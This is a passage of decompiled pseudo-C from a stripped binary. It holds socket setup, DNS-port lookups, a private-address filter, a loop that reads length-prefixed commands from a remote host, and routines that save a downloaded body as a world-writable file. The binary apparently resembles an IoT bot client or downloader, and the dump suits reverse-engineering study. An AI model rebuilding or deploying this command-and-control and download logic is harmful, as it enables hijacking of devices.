      iVar2 = iVar2 + 1;
      if (iVar1 == 0) {
        return iVar3;
      }
    } while (iVar2 <= param_2 - param_4);
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_0000f998 @ 0000f998
// ---------------------------------------------------------

undefined1 *
FUN_0000f998(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
            int *param_5)

{
  undefined4 uVar1;
  undefined1 *puVar2;
  undefined1 *puVar3;
  int iVar4;
  
  uVar1 = FUN_0002c960(param_3);
  puVar2 = (undefined1 *)FUN_0000f92c(param_1,param_2,param_3,uVar1);
  uVar1 = FUN_0002c960(param_4);
  puVar3 = (undefined1 *)FUN_0000f92c(param_1,param_2,param_4,uVar1);
  if ((puVar3 == (undefined1 *)0x0 || puVar2 == (undefined1 *)0x0) || (puVar3 <= puVar2)) {
    puVar2 = (undefined1 *)0x0;
  }
  else {
    *puVar3 = 0;
    iVar4 = FUN_0002c960(param_3);
    puVar2 = puVar2 + iVar4;
    *param_5 = (int)puVar3 - (int)puVar2;
  }
  return puVar2;
}

// ---------------------------------------------------------
// Function: FUN_0000fa34 @ 0000fa34
// ---------------------------------------------------------

undefined4 FUN_0000fa34(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined1 auStack_34 [4];
  undefined4 local_30;
  undefined4 local_24;
  undefined4 local_20;
  undefined4 local_1c;
  undefined4 local_18;
  undefined4 local_14 [2];
  
  iVar1 = FUN_0002f5b8(2,2,0);
  if (iVar1 != -1) {
    local_20 = 0;
    local_24 = 2;
    local_1c = 0;
    local_18 = 0;
    local_20 = FUN_0002e92c(param_1);
    local_24 = CONCAT22(0x3500,(undefined2)local_24);
    iVar2 = FUN_00010fe4(iVar1,&local_24,0x10,3);
    if (iVar2 != -1) {
      local_14[0] = 0x10;
      iVar2 = FUN_0002f198(iVar1,auStack_34,local_14);
      if (iVar2 != -1) {
        uVar3 = FUN_0002e910(local_30);
        FUN_0002e910(local_30);
        uVar4 = FUN_0002c960();
        thunk_FUN_00036770(DAT_0000fb1c,uVar3,uVar4);
        FUN_00032800(iVar1);
        return 1;
      }
    }
    FUN_00032800(iVar1);
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_0000fb20 @ 0000fb20
// ---------------------------------------------------------

void FUN_0000fb20(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 uVar1;
  undefined1 auStack_41c [1024];
  undefined4 *local_1c;
  undefined4 uStack_8;
  undefined4 uStack_4;
  
  local_1c = &uStack_8;
  uStack_8 = param_3;
  uStack_4 = param_4;
  FUN_000299d0(auStack_41c,param_2,local_1c);
  uVar1 = FUN_0002c960(auStack_41c);
  FUN_0002f42c(param_1,auStack_41c,uVar1,0);
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000fb88 @ 0000fb88
// ---------------------------------------------------------

undefined4 FUN_0000fb88(uint param_1,uint param_2,int param_3,uint param_4)

{
  int *piVar1;
  int iVar2;
  uint uVar3;
  uint local_b0 [32];
  uint local_30 [6];
  
  iVar2 = 1 - param_2;
  if (1 < param_2) {
    iVar2 = 0;
  }
  if (iVar2 == 0 && -1 < (int)param_1) {
    uVar3 = param_4 >> 0x1f;
    if (param_3 == 0) {
      uVar3 = 1;
    }
    if (uVar3 == 0) {
      local_30[4] = 1;
      local_30[5] = uVar3;
      FUN_0002863c(param_1,0x5421,local_30 + 4);
      iVar2 = FUN_0002f0e0(param_1,param_2,param_3);
      if (iVar2 == 0) goto LAB_0000fc9c;
      piVar1 = (int *)FUN_0002933c();
      if (*piVar1 == 0x73) {
        local_30[0] = param_4;
        local_b0[0] = uVar3;
        iVar2 = 4;
        do {
          *(undefined4 *)(iVar2 + (int)local_b0) = 0;
          iVar2 = iVar2 + 4;
        } while (iVar2 != 0x80);
        uVar3 = param_1 >> 5;
        local_b0[uVar3] = local_b0[uVar3] | 1 << (param_1 & 0x1f);
        local_30[1] = 0;
        iVar2 = FUN_00028988(param_1 + 1,0,local_b0,0,local_30);
        if ((-1 < iVar2) && (iVar2 != 0)) {
          if (((int)local_b0[uVar3] >> (param_1 & 0x1f) & 1U) != 0) {
            local_30[3] = 0;
            local_30[2] = 4;
            iVar2 = FUN_0002f1dc(param_1,1,4,local_30 + 3,local_30 + 2);
            if ((iVar2 < 0) || (local_30[3] != 0)) goto LAB_0000fcf4;
          }
LAB_0000fc9c:
          FUN_0002863c(param_1,0x5421,local_30 + 5);
          return 0;
        }
      }
LAB_0000fcf4:
      FUN_0002863c(param_1,0x5421,local_30 + 5);
      return 0xffffffff;
    }
  }
  return 0xffffffff;
}

// ---------------------------------------------------------
// Function: FUN_0000fd10 @ 0000fd10
// ---------------------------------------------------------

undefined4 FUN_0000fd10(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  undefined1 auStack_1c4 [400];
  undefined1 auStack_34 [4];
  undefined4 local_30;
  undefined4 local_24;
  undefined4 local_20;
  undefined4 local_1c;
  undefined4 local_18;
  undefined4 local_14;
  
  iVar1 = FUN_0002f5b8(2,2,0);
  if (iVar1 != -1) {
    local_18 = 0;
    local_20 = 0;
    local_1c = 0;
    local_24 = 2;
    FUN_0002cb54(auStack_1c4,*DAT_0000fe44);
    iVar2 = FUN_0002d138(auStack_1c4,DAT_0000fe48);
    while (iVar2 != 0) {
      while (iVar2 = FUN_0002ef14(), iVar2 != 0) {
        thunk_FUN_00036770(&local_20,**(undefined4 **)(iVar2 + 0x10),*(undefined4 *)(iVar2 + 0xc));
        local_24 = CONCAT22(0x3500,(undefined2)local_24);
        FUN_0000fb88(iVar1,&local_24,0x10,3);
        local_14 = 0x10;
        iVar2 = FUN_0002f198(iVar1,auStack_34,&local_14);
        if (iVar2 != -1) {
          uVar3 = FUN_0002e910(local_30,DAT_0000fe48);
          FUN_0002cb54(param_1,uVar3);
          FUN_00032800(iVar1);
          return 1;
        }
        iVar2 = FUN_0002d138(0);
        if (iVar2 == 0) goto LAB_0000fe08;
      }
      iVar2 = FUN_0002d138(0,DAT_0000fe48);
    }
LAB_0000fe08:
    FUN_00032800(iVar1);
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_0000fe4c @ 0000fe4c
// ---------------------------------------------------------

bool FUN_0000fe4c(undefined4 param_1)

{
  bool bVar1;
  undefined4 local_18;
  undefined4 local_14;
  int local_10;
  int local_c;
  
  local_18 = 0;
  local_c = 0;
  local_10 = 0;
  local_14 = 0;
  FUN_0002b728(param_1,DAT_0000ff44,&local_c,&local_10,&local_14,&local_18);
  if ((((local_c == 0 || local_c == 0xff) || (bVar1 = false, local_c == 10)) || (local_c == 0x7f))
     || (local_c - 0xe0U < 0x10)) {
    bVar1 = true;
  }
  else if (local_c == 0xac) {
    bVar1 = local_10 - 0x10U < 0x10;
  }
  else if (local_c == 0xc0) {
    bVar1 = local_10 == 0xa8;
  }
  else if (local_c == 100) {
    bVar1 = local_10 - 0x40U < 0x40;
  }
  else if (local_c == 0xa9) {
    bVar1 = local_10 == 0xfe;
  }
  return bVar1;
}

// ---------------------------------------------------------
// Function: FUN_0000ff48 @ 0000ff48
// ---------------------------------------------------------

int FUN_0000ff48(undefined4 param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  undefined1 *puVar5;
  uint uVar6;
  undefined1 *puVar7;
  undefined2 local_38;
  ushort local_36;
  int local_34 [4];
  undefined4 uStack_24;
  
  local_34[3] = *DAT_00010154;
  uStack_24 = DAT_00010154[1];
  iVar2 = FUN_0002f5b8(2,1,0);
  if (iVar2 == -1) {
    return 0;
  }
  FUN_0002f570(iVar2,1,0x14,local_34 + 3,8);
  local_36 = (ushort)((uint)(param_2 << 0x10) >> 8) | (ushort)(byte)((uint)param_2 >> 8);
  local_38 = 2;
  iVar3 = FUN_0002e92c(param_1);
  if (iVar3 == -1) {
    iVar3 = FUN_0002ef14(param_1);
    if (iVar3 == 0) goto LAB_000100dc;
    thunk_FUN_00036770(local_34,**(undefined4 **)(iVar3 + 0x10),*(undefined4 *)(iVar3 + 0xc));
    iVar3 = local_34[0];
  }
  local_34[0] = iVar3;
  iVar3 = 0;
  local_34[1] = 0;
  local_34[2] = 0;
  iVar4 = FUN_0000fb88(iVar2,&local_38,0x10,5);
  if (iVar4 == 0) {
    FUN_0000fb20(iVar2,DAT_00010158);
    iVar1 = DAT_0001015c;
    FUN_0000fb20(iVar2,DAT_00010160,param_1);
    FUN_0000fb20(iVar2,DAT_00010164);
    FUN_0002c8a0(iVar1,0,0x200);
    iVar3 = 0;
    iVar4 = 0;
    do {
      iVar3 = FUN_000329b0(iVar2,iVar3 + iVar1,0x200 - iVar3);
      iVar4 = iVar4 + iVar3;
      if (iVar3 == 0) break;
    } while (iVar4 < 0x200);
    iVar3 = FUN_0002ce60(DAT_0001015c,DAT_00010164);
    if (iVar3 != 0) {
      iVar4 = FUN_0002ce60(iVar3 + 4,param_3);
      if (iVar4 != 0) {
        puVar5 = (undefined1 *)FUN_0002ca64(iVar3 + 4,0x3a);
        if (puVar5 != (undefined1 *)0x0) {
          puVar7 = puVar5 + 1;
          *puVar5 = 0;
          uVar6 = FUN_0002c960(puVar7);
          if (((uVar6 < 0x11) && (iVar3 = FUN_0000fe4c(param_1), iVar3 == 0)) &&
             (iVar3 = FUN_00015924(puVar7), iVar3 != 0)) {
            FUN_0002cb54(param_4,puVar7);
          }
        }
        FUN_00032800(iVar2);
        return 1;
      }
      FUN_00032800(iVar2);
      return 0;
    }
  }
LAB_000100dc:
  FUN_00032800(iVar2);
  return iVar3;
}

// ---------------------------------------------------------
// Function: FUN_00010168 @ 00010168
// ---------------------------------------------------------

uint FUN_00010168(undefined4 param_1)

{
  byte local_c;
  byte local_b;
  byte local_a;
  byte local_9;
  
  FUN_0002b728(param_1,DAT_000101bc,&local_9,&local_a,&local_b,&local_c);
  return (uint)local_a << 0x10 | (uint)local_9 << 0x18 | (uint)local_c | (uint)local_b << 8;
}

// ---------------------------------------------------------
// Function: FUN_000101c0 @ 000101c0
// ---------------------------------------------------------

void FUN_000101c0(void)

{
  int *piVar1;
  
  piVar1 = DAT_000101ec;
  if (*DAT_000101ec != -1) {
    FUN_00032800();
  }
  *piVar1 = -1;
  FUN_000326a8(1);
  return;
}

// ---------------------------------------------------------
// Function: FUN_000101f0 @ 000101f0
// ---------------------------------------------------------

void FUN_000101f0(undefined4 param_1,undefined4 param_2)

{
  uint *puVar1;
  uint *puVar2;
  uint *puVar3;
  undefined2 *puVar4;
  undefined1 uVar5;
  int iVar6;
  int iVar7;
  uint uVar8;
  int *piVar9;
  undefined4 uVar10;
  undefined1 *puVar11;
  int extraout_r1;
  uint uVar12;
  int iVar13;
  undefined1 auStack_578 [1024];
  uint local_178 [32];
  uint local_f8 [32];
  undefined1 auStack_78 [32];
  undefined1 auStack_58 [16];
  undefined4 local_48;
  undefined4 local_44;
  undefined1 auStack_40 [8];
  undefined4 local_38;
  int local_34;
  undefined1 auStack_30 [6];
  ushort local_2a [3];
  
  iVar6 = FUN_0003210c();
  if (0 < iVar6 || iVar6 == -1) {
    return;
  }
  FUN_0002f64c(auStack_40);
  FUN_0002f5fc(auStack_40,2);
  FUN_00028a4c(0,auStack_40,0);
  FUN_0002f660(0x11,1);
  FUN_00021774();
  FUN_00020974();
  FUN_00027cfc(auStack_78,0x20);
  iVar6 = FUN_00027bb4(param_2);
  if (iVar6 < 0x20) {
    FUN_00027cc8(auStack_78,param_2);
  }
  FUN_0000af74();
  puVar2 = DAT_00010918;
  puVar1 = DAT_00010914;
  iVar6 = 0;
LAB_000102b0:
  do {
    while ((iVar7 = FUN_0000f71c(DAT_00010920,DAT_00010924,600,1,DAT_0001091c), iVar7 == 1 &&
           (iVar7 = FUN_0000f998(DAT_0001091c,0x271,DAT_00010938,DAT_0001093c,auStack_30),
           iVar7 != 0))) {
      iVar7 = FUN_0002d138(iVar7,DAT_00010940);
      *DAT_00010928 = iVar7;
      if (iVar7 != 0) {
        iVar7 = FUN_0002d138(0,DAT_00010940);
        if ((iVar7 != 0) && (iVar13 = FUN_0000f56c(), iVar13 != 0)) {
          iVar7 = FUN_000315ac(iVar7);
          *DAT_00010944 = iVar7;
        }
        break;
      }
LAB_00010518:
      FUN_000326a8(3);
    }
    if ((*DAT_00010928 == 0) || (iVar7 = FUN_00027bb4(), iVar7 < 4)) goto LAB_00010518;
    local_f8[0] = 0;
    iVar7 = 4;
    do {
      iVar13 = iVar7;
      *(undefined4 *)(iVar13 + (int)local_f8) = 0;
      iVar7 = iVar13 + 4;
    } while (iVar13 + 4 != 0x80);
    local_178[0] = 0;
    iVar13 = iVar13 + -0x78;
    do {
      iVar7 = 0;
      *(undefined4 *)(iVar13 + (int)local_178) = 0;
      iVar13 = iVar13 + 4;
    } while (iVar13 != 0x80);
    uVar8 = *puVar1;
    if (uVar8 != 0xffffffff) {
      local_f8[uVar8 >> 5] = local_f8[uVar8 >> 5] | 1 << (uVar8 & 0x1f);
    }
    if (*puVar2 == 0xffffffff) {
      uVar8 = FUN_0002f5b8(2,1,0);
      *DAT_00010918 = uVar8;
      if (uVar8 != 0xffffffff) {
        uVar12 = FUN_000283a0(uVar8,3,0);
        FUN_000283a0(uVar8,4,uVar12 | 0x800);
        iVar13 = FUN_00015924(*DAT_00010928);
        puVar4 = DAT_00010948;
        if (iVar13 == 0) {
          puVar11 = (undefined1 *)FUN_00020e74(*DAT_00010928);
          puVar4 = DAT_00010948;
          if (puVar11 != (undefined1 *)0x0) {
            *DAT_00010948 = 2;
            iVar7 = *(int *)(puVar11 + 4);
            uVar10 = FUN_000207f0();
            FUN_00028198(uVar10,*puVar11);
            *(undefined4 *)(puVar4 + 2) = *(undefined4 *)(iVar7 + extraout_r1 * 4);
            FUN_00020dd4(puVar11);
            puVar4[1] = (ushort)((uint)(*DAT_00010944 << 0x10) >> 8) |
                        (ushort)(byte)((uint)*DAT_00010944 >> 8);
          }
        }
        else {
          iVar13 = *DAT_00010928;
          *DAT_00010948 = 2;
          uVar10 = FUN_0002e92c(iVar13);
          puVar4[1] = (ushort)((uint)(*DAT_00010944 << 0x10) >> 8) |
                      (ushort)(byte)((uint)*DAT_00010944 >> 8);
          *(undefined4 *)(puVar4 + 2) = uVar10;
        }
        puVar4 = DAT_00010948;
        uVar8 = *puVar2;
        *DAT_0001092c = '\x01';
        FUN_0002f0e0(uVar8,puVar4,0x10);
      }
    }
    if (*DAT_0001092c == '\0') {
      uVar8 = *puVar2;
      local_f8[uVar8 >> 5] = local_f8[uVar8 >> 5] | 1 << (uVar8 & 0x1f);
    }
    else {
      uVar8 = *puVar2;
      local_178[uVar8 >> 5] = local_178[uVar8 >> 5] | 1 << (uVar8 & 0x1f);
    }
    if ((int)uVar8 < (int)*puVar1) {
      uVar8 = *puVar1;
    }
    local_48 = 10;
    local_44 = 0;
    iVar13 = FUN_00028988(uVar8 + 1,local_f8,local_178,0,&local_48);
  } while (iVar13 == -1);
  if (iVar13 == 0) {
    iVar13 = iVar6 + ((int)((ulonglong)((longlong)DAT_00010930 * (longlong)iVar6) >> 0x20) -
                     (iVar6 >> 0x1f)) * -6;
    local_2a[0] = 0;
    iVar6 = iVar6 + 1;
    if (iVar13 == 0) {
      FUN_0002f42c(*puVar2,local_2a,2,0x4000);
    }
  }
  puVar3 = DAT_00010918;
  uVar8 = *puVar1;
  if ((uVar8 != 0xffffffff) && (((int)local_f8[uVar8 >> 5] >> (uVar8 & 0x1f) & 1U) != 0)) {
    local_34 = 0x10;
    FUN_0002efe4(uVar8,auStack_58,&local_34);
    FUN_0000ac8c();
    FUN_0002871c(-iVar7,9);
                    /* WARNING: Subroutine does not return */
    FUN_000317dc(0);
  }
  if (*DAT_0001092c == '\0') {
    uVar8 = *puVar2;
    if ((uVar8 == 0xffffffff) || (((int)local_f8[uVar8 >> 5] >> (uVar8 & 0x1f) & 1U) == 0))
    goto LAB_000102b0;
    piVar9 = (int *)FUN_0002933c();
    *piVar9 = 0;
    iVar7 = FUN_0002f2a8(*puVar3,local_2a,2,0x4002);
    if (iVar7 == -1) {
LAB_00010664:
      if (*piVar9 == 4 || *piVar9 == 0xb) goto LAB_000102b0;
    }
    else if (iVar7 != 0) {
      if (local_2a[0] == 0) {
        FUN_0002f2a8(*puVar3,local_2a,2,0x4000);
        goto LAB_000102b0;
      }
      local_2a[0] = local_2a[0] >> 8 | local_2a[0] << 8;
      if (0x400 < local_2a[0]) {
        FUN_00032800(*puVar3);
        *puVar3 = 0xffffffff;
        goto LAB_000102b0;
      }
      *piVar9 = 0;
      iVar7 = FUN_0002f2a8(*puVar3,auStack_578,local_2a[0],0x4002);
      if (iVar7 == -1) goto LAB_00010664;
      if (iVar7 != 0) {
        FUN_0002f2a8(*puVar3,local_2a,2,0x4000);
        local_2a[0] = local_2a[0] >> 8 | local_2a[0] << 8;
        FUN_0002f2a8(*puVar3,auStack_578,local_2a[0],0x4000);
        if (local_2a[0] != 0) {
          FUN_0000acf4(auStack_578);
        }
        goto LAB_000102b0;
      }
    }
  }
  else {
    uVar8 = *puVar2;
    uVar12 = local_178[uVar8 >> 5];
    *DAT_0001092c = '\0';
    puVar3 = DAT_00010918;
    if (((int)uVar12 >> (uVar8 & 0x1f) & 1U) != 0) {
      local_34 = 0;
      local_38 = 4;
      FUN_0002f1dc(uVar8,1,4,&local_34,&local_38);
      if (local_34 == 0) {
        uVar5 = FUN_00027bb4(auStack_78);
        local_2a[0] = CONCAT11(local_2a[0]._1_1_,uVar5);
        uVar10 = FUN_00028008();
        *DAT_0001094c = uVar10;
        FUN_0002f42c(*puVar3,DAT_00010950,4,0x4000);
        FUN_0002f42c(*puVar3,local_2a,1,0x4000);
        if ((char)local_2a[0] != '\0') {
          FUN_0002f42c(*puVar3,auStack_78,(char)local_2a[0],0x4000);
        }
      }
      else {
        FUN_00032800(*puVar3);
        *puVar3 = 0xffffffff;
        uVar8 = FUN_000207f0();
        FUN_000326a8(uVar8 + (uint)((ulonglong)uVar8 * (ulonglong)DAT_00010934 >> 0x23) * -10 + 1);
      }
      goto LAB_000102b0;
    }
  }
  FUN_000101c0();
  goto LAB_000102b0;
}

// ---------------------------------------------------------
// Function: FUN_00010954 @ 00010954
// ---------------------------------------------------------

int FUN_00010954(undefined4 param_1,int param_2)

{
  int iVar1;
  int iVar2;
  undefined1 auStack_1028 [4100];
  
  FUN_0002c8a0(auStack_1028,0);
  iVar2 = 0;
  do {
    iVar1 = FUN_000329b0(param_1,auStack_1028,0x1000);
    if (iVar1 < 1) break;
    iVar2 = iVar2 + iVar1;
  } while (iVar2 != param_2);
  FUN_00032800(param_1);
  return iVar2;
}

// ---------------------------------------------------------
// Function: FUN_000109d8 @ 000109d8
// ---------------------------------------------------------

undefined4 FUN_000109d8(undefined4 param_1)

{
  int iVar1;
  undefined1 auStack_60 [44];
  undefined4 local_34;
  
  iVar1 = FUN_00028ad8(param_1,auStack_60);
  if (iVar1 == -1) {
    local_34 = 0;
  }
  return local_34;
}

// ---------------------------------------------------------
// Function: FUN_00010a00 @ 00010a00
// ---------------------------------------------------------

void FUN_00010a00(int param_1,int param_2)

{
  char cVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  int *piVar6;
  char *pcVar7;
  int iStack_24;
  int local_20 [2];
  
  iVar2 = *DAT_00010b9c;
  local_20[0] = DAT_00010b9c[1];
  local_20[1] = DAT_00010b9c[2];
  piVar6 = &iStack_24;
  iStack_24 = iVar2;
  do {
    if (iVar2 == 0) {
      iVar2 = FUN_0002ca64(param_1,0x3a);
joined_r0x00010b0c:
      if (iVar2 == 0) {
        uVar4 = FUN_0002ca64(param_1,0x2f);
        iVar2 = FUN_0002c960(param_1);
        iVar3 = FUN_0002c960(uVar4);
        FUN_0002cc88(param_2,param_1,iVar2 - iVar3);
        *(undefined2 *)(param_2 + 0x500) = 0x50;
        FUN_0002cb54(param_2 + 0x100,uVar4);
        iVar2 = FUN_0002ce10(param_2 + 0x100,0x2f);
        FUN_0002cb54(param_2 + 0x502,iVar2 + 1);
      }
      else {
        iVar3 = FUN_0002c960(param_1);
        iVar5 = FUN_0002c960(iVar2);
        pcVar7 = (char *)(iVar2 + 1);
        FUN_0002cc88(param_2,param_1,iVar3 - iVar5);
        FUN_0002b728(pcVar7,DAT_00010ba0,param_2 + 0x500);
        cVar1 = *(char *)(iVar2 + 1);
        while (cVar1 != '/') {
          pcVar7 = pcVar7 + 1;
          cVar1 = *pcVar7;
        }
        FUN_0002cb54(param_2 + 0x100,pcVar7);
        iVar2 = FUN_0002ce10(param_2 + 0x100,0x2f);
        FUN_0002cb54(param_2 + 0x502,iVar2 + 1);
      }
      return;
    }
    iVar3 = FUN_0002c960(iVar2);
    iVar2 = FUN_0002cb78(param_1,iVar2,iVar3);
    if (iVar2 == 0) {
      param_1 = param_1 + iVar3;
      iVar2 = FUN_0002ca64(param_1,0x3a);
      goto joined_r0x00010b0c;
    }
    piVar6 = piVar6 + 1;
    iVar2 = *piVar6;
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_00010ba4 @ 00010ba4
// ---------------------------------------------------------

int FUN_00010ba4(undefined4 param_1)

{
  undefined4 uVar1;
  int iVar2;
  int iVar3;
  int in_stack_000005f8;
  undefined1 auStack_1028 [4096];
  
  FUN_00028bac(0x49);
  FUN_0002c8a0(auStack_1028,0,0x1000);
  uVar1 = FUN_00032890(&stack0x000004f6,0x241,0x1ff);
  iVar3 = 0;
  do {
    iVar2 = FUN_000329b0(param_1,auStack_1028,0x1000);
    if (iVar2 < 1) break;
    iVar3 = iVar3 + iVar2;
    FUN_00032920(uVar1,auStack_1028,iVar2);
  } while (iVar3 != in_stack_000005f8);
  FUN_00032800(uVar1);
  return iVar3;
}

// ---------------------------------------------------------
// Function: FUN_00010c5c @ 00010c5c
// ---------------------------------------------------------

undefined4 FUN_00010c5c(undefined4 param_1,undefined4 *param_2)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  char local_2020 [4096];
  char acStack_1020 [4096];
  
  FUN_0002c8a0(acStack_1020,0,0x1000);
  do {
    FUN_0002c8a0(local_2020,0,0x1000);
    iVar3 = 0;
    while( true ) {
      iVar1 = FUN_000329b0(param_1,acStack_1020,1);
      if (iVar1 == 0) {
        return param_1;
      }
      local_2020[iVar3] = acStack_1020[0];
      if (acStack_1020[0] == '\n') break;
      iVar3 = iVar3 + 1;
    }
    iVar3 = FUN_0002ce60(local_2020,DAT_00010da0);
    if (iVar3 != 0) {
      iVar3 = FUN_0002ca64(iVar3,0x20);
      uVar2 = FUN_000315ac(iVar3 + 1);
      param_2[0xc5] = uVar2;
    }
    iVar3 = FUN_0002ce60(local_2020,DAT_00010da4);
    if (iVar3 != 0) {
      iVar3 = FUN_0002ca64(iVar3,0x3a);
      uVar2 = FUN_000315e8(iVar3 + 1,0,10);
      *param_2 = uVar2;
    }
    iVar3 = FUN_0002ce60(local_2020,DAT_00010da8);
    if (iVar3 != 0) {
      iVar3 = FUN_0002ca64(iVar3,0x3a);
      FUN_0002cb54(param_2 + 1,iVar3 + 1);
      iVar3 = FUN_0002c960(iVar3 + 1);
      *(undefined1 *)((int)param_2 + iVar3 + 3) = 0;
    }
  } while ((local_2020[0] != '\r') || (local_2020[1] != '\n'));
  return param_1;
}

// ---------------------------------------------------------
// Function: FUN_00010dac @ 00010dac
// ---------------------------------------------------------

void FUN_00010dac(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 uVar1;
  int in_stack_000005f8;
  undefined4 in_stack_000005fc;
  undefined4 in_stack_00000600;
  undefined4 in_stack_00000604;
  undefined4 in_stack_00000608;
  undefined4 in_stack_0000060c;
  undefined4 in_stack_00000610;
  undefined4 in_stack_00000614;
  undefined1 auStack_1020 [4096];
  undefined4 local_c;
  undefined4 uStack_8;
  undefined4 uStack_4;
  
  local_c = param_2;
  uStack_8 = param_3;
  uStack_4 = param_4;
  FUN_0002c8a0(auStack_1020,0,0x1000);
  if (in_stack_000005f8 == 1) {
    FUN_00029a24(auStack_1020,DAT_00010ea8,&stack0x000000f4,&local_c,in_stack_000005fc,
                 in_stack_00000604,in_stack_00000600,in_stack_00000614,in_stack_00000608,
                 in_stack_0000060c,in_stack_00000610);
  }
  else {
    FUN_00029a24(auStack_1020,DAT_00010ea4,&stack0x000000f4,&local_c);
  }
  uVar1 = FUN_0002c960(auStack_1020);
  FUN_00032920(param_1,auStack_1020,uVar1);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00010eac @ 00010eac
// ---------------------------------------------------------

undefined4 FUN_00010eac(undefined4 param_1,int param_2)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  int local_20;
  int local_1c;
  int local_18;
  uint local_14 [2];
  
  iVar1 = FUN_0002b728(param_1,DAT_00010fdc,local_14,&local_18,&local_1c,&local_20);
  if (((((iVar1 == 4) && (local_14[0] < 0x100)) && (-1 < local_18)) &&
      ((local_18 < 0x100 && (-1 < local_1c)))) &&
     ((local_1c < 0x100 && ((-1 < local_20 && (local_20 < 0x100)))))) {
    FUN_0002cb54(param_2 + 0x204,param_1);
    uVar2 = DAT_00010fe0[1];
    uVar3 = DAT_00010fe0[2];
    *(undefined4 *)(param_2 + 0x214) = *DAT_00010fe0;
    *(undefined4 *)(param_2 + 0x218) = uVar2;
    uVar2 = 0;
    *(short *)(param_2 + 0x21c) = (short)uVar3;
    *(char *)(param_2 + 0x21e) = (char)((uint)uVar3 >> 0x10);
  }
  else {
    iVar1 = FUN_0002ef14(param_1);
    if (iVar1 == 0) {
      uVar2 = 0xffffffff;
    }
    else {
      FUN_0002e5e8(2,**(undefined4 **)(iVar1 + 0x10),param_2 + 0x204,0x10);
      if (**(int **)(iVar1 + 4) == 0) {
        uVar2 = DAT_00010fe0[1];
        uVar3 = DAT_00010fe0[2];
        *(undefined4 *)(param_2 + 0x214) = *DAT_00010fe0;
        *(undefined4 *)(param_2 + 0x218) = uVar2;
        *(short *)(param_2 + 0x21c) = (short)uVar3;
        *(char *)(param_2 + 0x21e) = (char)((uint)uVar3 >> 0x10);
        uVar2 = 0;
      }
      else {
        FUN_0002cb54(param_2 + 0x214,**(int **)(iVar1 + 4));
        uVar2 = 0;
      }
    }
  }
  return uVar2;
}

// ---------------------------------------------------------
// Function: FUN_00010fe4 @ 00010fe4
// ---------------------------------------------------------

undefined4 FUN_00010fe4(uint param_1,uint param_2,int param_3,uint param_4)

{
  int *piVar1;
  int iVar2;
  uint uVar3;
  uint local_b0 [32];
  uint local_30 [6];
  
  iVar2 = 1 - param_2;
  if (1 < param_2) {
    iVar2 = 0;
  }
  if (iVar2 == 0 && -1 < (int)param_1) {
    uVar3 = param_4 >> 0x1f;
    if (param_3 == 0) {
      uVar3 = 1;
    }
    if (uVar3 == 0) {
      local_30[4] = 1;
      local_30[5] = uVar3;
      FUN_0002863c(param_1,0x5421,local_30 + 4);
      iVar2 = FUN_0002f0e0(param_1,param_2,param_3);
      if (iVar2 == 0) goto LAB_000110f8;
      piVar1 = (int *)FUN_0002933c();
      if (*piVar1 == 0x73) {
        local_30[0] = param_4;
        local_b0[0] = uVar3;
        iVar2 = 4;
        do {
          *(undefined4 *)(iVar2 + (int)local_b0) = 0;
          iVar2 = iVar2 + 4;
        } while (iVar2 != 0x80);
        uVar3 = param_1 >> 5;
        local_b0[uVar3] = local_b0[uVar3] | 1 << (param_1 & 0x1f);
        local_30[1] = 0;
        iVar2 = FUN_00028988(param_1 + 1,0,local_b0,0,local_30);
        if ((-1 < iVar2) && (iVar2 != 0)) {
          if (((int)local_b0[uVar3] >> (param_1 & 0x1f) & 1U) != 0) {
            local_30[3] = 0;
            local_30[2] = 4;
            iVar2 = FUN_0002f1dc(param_1,1,4,local_30 + 3,local_30 + 2);
            if ((iVar2 < 0) || (local_30[3] != 0)) goto LAB_00011150;
          }
LAB_000110f8:
          FUN_0002863c(param_1,0x5421,local_30 + 5);
          return 0;
        }
      }
LAB_00011150:
      FUN_0002863c(param_1,0x5421,local_30 + 5);
      return 0xffffffff;
    }
  }
  return 0xffffffff;
}

// ---------------------------------------------------------
// Function: FUN_0001116c @ 0001116c
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */

int FUN_0001116c(undefined4 param_1,uint param_2)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  int *piVar4;
  undefined2 local_38;
  ushort local_36;
  undefined1 auStack_34 [12];
  int local_28;
  undefined2 local_24;
  int local_20 [2];
  
  iVar1 = FUN_0002f5b8(2,1,0);
  if (iVar1 == -1) {
    return -1;
  }
  local_36 = (ushort)(param_2 >> 8) | (ushort)((param_2 & 0xff) << 8);
  local_38 = 2;
  FUN_0002e270(2,param_1,auStack_34);
  uVar2 = FUN_000283a0(iVar1,3,0);
  FUN_000283a0(iVar1,4,uVar2 | 0x800);
  iVar3 = FUN_00010fe4(iVar1,&local_38,0x10,5);
  if (iVar3 == 0) {
LAB_00011278:
    FUN_000283a0(iVar1,4,uVar2 & 0xfffff7ff);
  }
  else {
    piVar4 = (int *)FUN_0002933c();
    if (*piVar4 == 0x73) {
      local_24 = 4;
      local_28 = iVar1;
      iVar3 = FUN_00028814(&local_28,1,3000);
      if (iVar3 == 1) {
        local_20[1] = 4;
        FUN_0002f1dc(iVar1,1,4,local_20,local_20 + 1);
        *piVar4 = local_20[0];
        if (local_20[0] != 0) {
          FUN_000283a0(iVar1,4,uVar2 & 0xfffff7ff);
          FUN_00032800(iVar1);
          return -1;
        }
        FUN_00032800(iVar1);
        goto LAB_00011278;
      }
      if (iVar3 != 0) {
        FUN_00032800(iVar1);
        goto LAB_00011214;
      }
      *piVar4 = 0x6e;
